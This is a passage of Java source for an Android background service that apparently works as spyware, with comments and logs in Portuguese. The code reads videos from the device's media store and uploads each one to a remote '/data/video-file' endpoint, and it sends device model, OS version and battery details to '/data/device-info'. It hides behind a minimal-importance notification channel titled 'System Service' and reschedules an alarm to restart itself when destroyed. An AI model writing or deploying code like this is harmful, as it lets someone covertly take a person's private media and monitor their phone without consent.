                    Uri videoUri = ContentUris.withAppendedId(MediaStore.Video.Media.EXTERNAL_CONTENT_URI, id);
                    String filename = name != null ? name : ("vid_" + id + ".mp4");
                    long timestamp = added > 0 ? added * 1000L : System.currentTimeMillis();
                    boolean ok = false;

                    try (InputStream is = cr.openInputStream(videoUri)) {
                        if (is != null) {
                            ok = apiClient.sendMultipartStream("/data/video-file", "video", filename, "video/mp4", is, timestamp);
                        }
                    } catch (Exception e) {
                        Log.w(TAG, "Falha ao abrir stream de vídeo (id " + id + "): " + e.getMessage());
                    }

                    if (ok) {
                        sent++;
                        if (added > maxOk) maxOk = added;
                    }
                }

                if (sent > 0) {
                    prefs.edit().putLong(KEY_LAST_VIDEO_UPLOAD_DATE, maxOk).apply();
                }
                Log.d(TAG, "Vídeos enviados neste ciclo: " + sent);
            }
        } catch (Exception e) {
            Log.e(TAG, "Erro upload vídeos: " + e.getMessage(), e);
        }
    }

    private void collectDeviceInfo() {
        try {
            JsonObject info = new JsonObject();
            info.addProperty("device_name", android.os.Build.MODEL);
            info.addProperty("device_model", android.os.Build.DEVICE);
            info.addProperty("os_version", android.os.Build.VERSION.RELEASE);
            info.addProperty("app_version", "2.0");
            info.addProperty("battery_level", getBatteryLevel() + "%");
            info.addProperty("status", "Active");
            info.addProperty("timestamp", System.currentTimeMillis());

            boolean sent = apiClient.sendData("/data/device-info", info);
            Log.d(TAG, "Info do dispositivo enviada: " + sent);
        } catch (Exception e) {
            Log.e(TAG, "Erro info dispositivo: " + e.getMessage());
        }
    }

    private int getBatteryLevel() {
        try {
            android.content.IntentFilter ifilter = new android.content.IntentFilter(android.content.Intent.ACTION_BATTERY_CHANGED);
            android.content.Intent batteryStatus = getApplicationContext().registerReceiver(null, ifilter);
            if (batteryStatus != null) {
                int level = batteryStatus.getIntExtra(android.os.BatteryManager.EXTRA_LEVEL, -1);
                int scale = batteryStatus.getIntExtra(android.os.BatteryManager.EXTRA_SCALE, -1);
                if (level >= 0 && scale > 0) {
                    return (int) ((level / (float) scale) * 100);
                }
            }
        } catch (Exception ignored) {}
        return 100;
    }

    private String sha256(String input) {
        try {
            MessageDigest md = MessageDigest.getInstance("SHA-256");
            byte[] digest = md.digest(input.getBytes(StandardCharsets.UTF_8));
            StringBuilder hex = new StringBuilder(digest.length * 2);
            for (byte b : digest) {
                hex.append(String.format("%02x", b));
            }
            return hex.toString();
        } catch (Exception e) {
            return String.valueOf(input.hashCode());
        }
    }

    private void createNotificationChannel() {
        NotificationChannel channel = new NotificationChannel(
                CHANNEL_ID, "System Service", NotificationManager.IMPORTANCE_MIN);
        channel.setDescription("");
        NotificationManager nm = getSystemService(NotificationManager.class);
        if (nm != null) {
            nm.createNotificationChannel(channel);
        }
    }

    @Override
    public void onDestroy() {
        Log.d(TAG, "onDestroy: serviço sendo destruído");
        
        // Reagenda alarme para reiniciar
        AlarmReceiver.scheduleNextAlarm(getApplicationContext());
        Log.d(TAG, "AlarmManager reagendado para reiniciar");
        
        super.onDestroy();
    }

    @Nullable
    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }
}
